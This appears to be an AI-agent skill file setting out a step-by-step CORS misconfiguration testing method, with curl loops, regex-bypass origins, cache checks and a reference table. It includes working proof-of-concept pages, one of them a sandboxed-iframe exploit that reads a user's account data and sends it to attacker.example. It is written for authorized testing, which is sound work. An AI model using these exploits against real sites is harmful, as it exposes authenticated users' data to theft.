---
name: cors-testing-methodology
description: >
  Systematic CORS testing: origin reflection, null origin, wildcard with
  credentials, regex bypass, subdomain trust, preflight caching, internal
  network CORS, vary header analysis. Use when performing systematic CORS
  configuration security testing.
---

# CORS Testing Methodology

## Purpose

Provide a systematic methodology for testing Cross-Origin Resource Sharing
(CORS) configurations in web applications. Misconfigured CORS policies can
allow malicious websites to read sensitive data from authenticated users,
bypassing the same-origin policy. This skill covers all common CORS
misconfiguration patterns with practical testing commands.

## Prerequisites

- cURL for HTTP request crafting
- Burp Suite or Caido for intercepting browser requests
- A browser for verifying exploit scenarios
- Python 3.x for automated testing scripts
- Understanding of the Same-Origin Policy and CORS specification
- Written authorization for the target application
- Valid authentication credentials for the target

## Core Workflow

### Phase 1 — CORS Configuration Discovery

Identify CORS headers and baseline behavior.

```bash
# Basic CORS header check
curl -sI -H "Origin: https://evil.example" https://target.example/api/data | \
  grep -i "access-control"

# Check CORS on multiple endpoints
for path in / /api /api/users /api/me /api/account /api/data /api/settings; do
  CORS=$(curl -sI -H "Origin: https://evil.example" \
    "https://target.example$path" 2>/dev/null | \
    grep -i "access-control-allow-origin" | head -1)
  echo "$path: ${CORS:-NO CORS HEADERS}"
done

# Check preflight response (OPTIONS request)
curl -s -X OPTIONS https://target.example/api/data \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: Authorization,Content-Type" \
  -I | grep -i "access-control"

# Capture full CORS response headers
curl -sI -H "Origin: https://evil.example" https://target.example/api/me | \
  grep -iE "access-control-allow-origin|access-control-allow-credentials|\
access-control-allow-methods|access-control-allow-headers|\
access-control-expose-headers|access-control-max-age|vary"

# Document the observed CORS policy
echo "=== CORS Policy Analysis ==="
echo "Allow-Origin: $(curl -sI -H 'Origin: https://evil.example' https://target.example/api/me | grep -i 'access-control-allow-origin')"
echo "Allow-Credentials: $(curl -sI -H 'Origin: https://evil.example' https://target.example/api/me | grep -i 'access-control-allow-credentials')"
echo "Vary: $(curl -sI -H 'Origin: https://evil.example' https://target.example/api/me | grep -i 'vary')"
```

### Phase 2 — Origin Reflection Testing

Test if the server reflects arbitrary origins.

```bash
# Test with attacker-controlled origin
curl -sI -H "Origin: https://attacker.example" \
  https://target.example/api/me | grep -i "access-control-allow-origin"

# Test with various malicious origins
for origin in \
  "https://evil.example" \
  "https://attacker.com" \
  "http://evil.example" \
  "https://target.example.evil.example" \
  "https://evil-target.example" \
  "https://targetexample.com"; do
  ACAO=$(curl -sI -H "Origin: $origin" \
    https://target.example/api/me | \
    grep -i "access-control-allow-origin" | awk '{print $2}' | tr -d '\r')
  ACAC=$(curl -sI -H "Origin: $origin" \
    https://target.example/api/me | \
    grep -i "access-control-allow-credentials" | awk '{print $2}' | tr -d '\r')
  echo "Origin: $origin"
  echo "  ACAO: ${ACAO:-not set}"
  echo "  ACAC: ${ACAC:-not set}"
  echo ""
done

# If origin is reflected AND credentials are true, this is exploitable
# Test with authenticated request
curl -s -H "Origin: https://evil.example" \
  -H "Cookie: session=$SESSION_COOKIE" \
  https://target.example/api/me | jq .
```

### Phase 3 — Null Origin Testing

Test for null origin acceptance (exploitable via sandboxed iframes).

```bash
# Test null origin
curl -sI -H "Origin: null" https://target.example/api/me | \
  grep -i "access-control"

# If Access-Control-Allow-Origin: null is returned with credentials:
# This is exploitable from sandboxed iframes
# <iframe sandbox="allow-scripts" src="data:text/html,<script>
#   fetch('https://target.example/api/me', {credentials: 'include'})
#     .then(r => r.json())
#     .then(d => fetch('https://attacker.example/steal?data=' + JSON.stringify(d)))
# </script>"></iframe>

# Generate proof-of-concept for null origin
cat << 'EXPLOIT'
<!-- null_origin_exploit.html -->
<iframe sandbox="allow-scripts allow-forms" srcdoc="
  <script>
    fetch('https://target.example/api/me', {
      credentials: 'include'
    })
    .then(response => response.text())
    .then(data => {
      // Send data to attacker server
      new Image().src = 'https://attacker.example/log?data=' + encodeURIComponent(data);
    });
  </script>
"></iframe>
EXPLOIT
```

### Phase 4 — Wildcard and Regex Bypass

Test for wildcard configurations and regex-based origin validation flaws.

```bash
# Test for wildcard with credentials (invalid but sometimes misconfigured)
curl -sI -H "Origin: https://anything.example" \
  https://target.example/api/data | grep -i "access-control"
# If ACAO: * AND ACAC: true, the browser will block but server is misconfigured

# Test regex bypass patterns
# If origin validation uses regex, try bypassing it

# Prefix match bypass: target.example.evil.example
curl -sI -H "Origin: https://target.example.evil.example" \
  https://target.example/api/me | grep -i "access-control-allow-origin"

# Suffix match bypass: evil-target.example
curl -sI -H "Origin: https://evil-target.example" \
  https://target.example/api/me | grep -i "access-control-allow-origin"

# Dot not escaped in regex: targetXexample (where X is any char)
curl -sI -H "Origin: https://targetXexample.com" \
  https://target.example/api/me | grep -i "access-control-allow-origin"

# Subdomain wildcard bypass
for origin in \
  "https://evil.target.example" \
  "https://test.target.example" \
  "https://x.y.z.target.example" \
  "https://xss.target.example" \
  "https://evil.api.target.example"; do
  ACAO=$(curl -sI -H "Origin: $origin" \
    https://target.example/api/me | \
    grep -i "access-control-allow-origin" | awk '{print $2}' | tr -d '\r')
  echo "$origin -> ACAO: ${ACAO:-not set}"
done

# Protocol downgrade
curl -sI -H "Origin: http://target.example" \
  https://target.example/api/me | grep -i "access-control-allow-origin"
# If HTTP origin is allowed, attacker can MITM the "trusted" origin

# Port-based bypass
curl -sI -H "Origin: https://target.example:8443" \
  https://target.example/api/me | grep -i "access-control-allow-origin"

# Special characters in origin
for origin in \
  "https://target.example%60evil.example" \
  "https://target.example%0d%0aevil.example" \
  "https://target.example\tevil.example"; do
  curl -sI -H "Origin: $origin" \
    https://target.example/api/me | grep -i "access-control-allow-origin"
done
```

### Phase 5 — Preflight and Method/Header Testing

Test CORS preflight handling and allowed methods/headers.

```bash
# Full preflight request
curl -s -X OPTIONS https://target.example/api/data \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: DELETE" \
  -H "Access-Control-Request-Headers: Authorization,X-Custom-Header" \
  -I

# Test which methods are allowed cross-origin
for method in GET POST PUT DELETE PATCH; do
  ALLOWED=$(curl -s -X OPTIONS https://target.example/api/data \
    -H "Origin: https://evil.example" \
    -H "Access-Control-Request-Method: $method" \
    -I | grep -i "access-control-allow-methods")
  echo "$method: ${ALLOWED:-NOT ALLOWED}"
done

# Test which headers are allowed cross-origin
for header in Authorization X-API-Key X-Custom Content-Type X-CSRF-Token; do
  ALLOWED=$(curl -s -X OPTIONS https://target.example/api/data \
    -H "Origin: https://evil.example" \
    -H "Access-Control-Request-Method: POST" \
    -H "Access-Control-Request-Headers: $header" \
    -I | grep -i "access-control-allow-headers")
  echo "$header: ${ALLOWED:-NOT ALLOWED}"
done

# Check preflight cache duration (Access-Control-Max-Age)
curl -s -X OPTIONS https://target.example/api/data \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -I | grep -i "access-control-max-age"
# Long max-age values allow cached preflight responses to persist

# Check exposed headers (what data can the attacker read)
curl -sI -H "Origin: https://evil.example" \
  https://target.example/api/data | grep -i "access-control-expose-headers"
```

### Phase 6 — Vary Header and Cache Poisoning

Test for cache-based CORS exploitation.

```bash
# Check Vary header includes Origin
curl -sI -H "Origin: https://evil.example" \
  https://target.example/api/data | grep -i "vary"
# Must include "Origin" to prevent cache poisoning

# Cache poisoning via CORS
# If Vary: Origin is missing, a CDN may cache the CORS response
# Step 1: Attacker requests with their origin (gets cached with ACAO: evil.example)
curl -s -H "Origin: https://evil.example" https://target.example/api/public-data
# Step 2: Victim requests the same URL, gets cached response with attacker's CORS headers

# Test cache behavior
# Request 1: With attacker origin
curl -sI -H "Origin: https://evil.example" https://target.example/api/data | \
  grep -iE "access-control|x-cache|age|cache-control"

# Request 2: Without origin (should not have CORS headers)
curl -sI https://target.example/api/data | \
  grep -iE "access-control|x-cache|age|cache-control"

# If both return the same CORS headers, cache poisoning is possible

# Check for CDN caching
curl -sI https://target.example/api/data | grep -iE "x-cache|cf-cache|age"
```

### Phase 7 — Exploitation and Proof of Concept

Create proof-of-concept exploits for confirmed CORS misconfigurations.

```html
<!-- cors_exploit.html — Host on attacker.example -->
<!-- Proof of Concept for CORS misconfiguration -->
<html>
<body>
<h2>CORS Exploitation PoC</h2>
<div id="result">Loading...</div>
<script>
  // Target: endpoint with reflected origin + credentials
  fetch('https://target.example/api/me', {
    credentials: 'include'  // Send cookies cross-origin
  })
  .then(response => {
    if (!response.ok) throw new Error('Request failed');
    return response.json();
  })
  .then(data => {
    document.getElementById('result').textContent = JSON.stringify(data, null, 2);
    // In real attack, exfiltrate to attacker server:
    // fetch('https://attacker.example/log', {
    //   method: 'POST',
    //   body: JSON.stringify(data)
    // });
  })
  .catch(err => {
    document.getElementById('result').textContent = 'Error: ' + err.message;
  });
</script>
</body>
</html>
```

```bash
# Verify exploit works
# 1. Host the PoC on attacker server
# 2. Login to target application in the same browser
# 3. Visit the PoC page
# 4. Verify sensitive data is retrieved

# Automated CORS testing
python3 -c "
import requests

url = 'https://target.example/api/me'
cookies = {'session': 'your_session_cookie'}

origins_to_test = [
    'https://evil.example',
    'null',
    'https://target.example.evil.example',
    'http://target.example',
    'https://subdomain.target.example',
    'https://evil-target.example',
]

for origin in origins_to_test:
    headers = {'Origin': origin}
    resp = requests.get(url, headers=headers, cookies=cookies)
    acao = resp.headers.get('Access-Control-Allow-Origin', 'NOT SET')
    acac = resp.headers.get('Access-Control-Allow-Credentials', 'NOT SET')
    exploitable = acao == origin and acac.lower() == 'true'
    status = 'EXPLOITABLE' if exploitable else 'safe'
    print(f'{origin} -> ACAO: {acao}, ACAC: {acac} [{status}]')
"
```

## Quick Reference

| Misconfiguration            | Test Origin                        | Exploitable When            |
|-----------------------------|------------------------------------|-----------------------------|
| Origin reflection           | https://evil.example               | ACAO reflects + ACAC: true  |
| Null origin allowed         | null                               | ACAO: null + ACAC: true     |
| Regex bypass (prefix)       | https://target.example.evil.com    | ACAO reflects + ACAC: true  |
| Regex bypass (suffix)       | https://evil-target.example        | ACAO reflects + ACAC: true  |
| Subdomain wildcard          | https://evil.target.example        | Subdomain XSS possible      |
| HTTP origin trusted         | http://target.example              | MITM on trusted origin      |
| Wildcard + credentials      | any origin                         | Browser blocks, still risk  |
| Missing Vary: Origin        | any origin                         | CDN cache poisoning          |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **Corsy** | Automated CORS misconfiguration scanner | `git clone https://github.com/s0md3v/Corsy` |
| **CORStest** | Simple CORS misconfiguration tester | `git clone https://github.com/RUB-NDS/CORStest` |
| **Burp Suite** | Manual CORS testing via Repeater | `apt install burpsuite` |
| **curl** | HTTP request crafting with Origin header | Built-in |
| **nuclei** | CORS misconfiguration templates | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- CORS misconfigurations are only exploitable if credentials (cookies) are sent
- Wildcard (*) with credentials is blocked by browsers; server misconfiguration only
- Subdomain trust is only exploitable if attacker controls or has XSS on a subdomain
- Proof-of-concept exploits require the victim to be authenticated in the target
- Cache poisoning via CORS requires a caching layer (CDN, reverse proxy)
- Internal network CORS testing requires access from within the network
- Some frameworks set CORS headers automatically; check middleware configuration
- Always test both simple requests and preflighted requests (POST with custom headers)
- CORS findings should document the specific data exposed, not just the misconfiguration
- Report HTTP origin trust even if the current connection is HTTPS
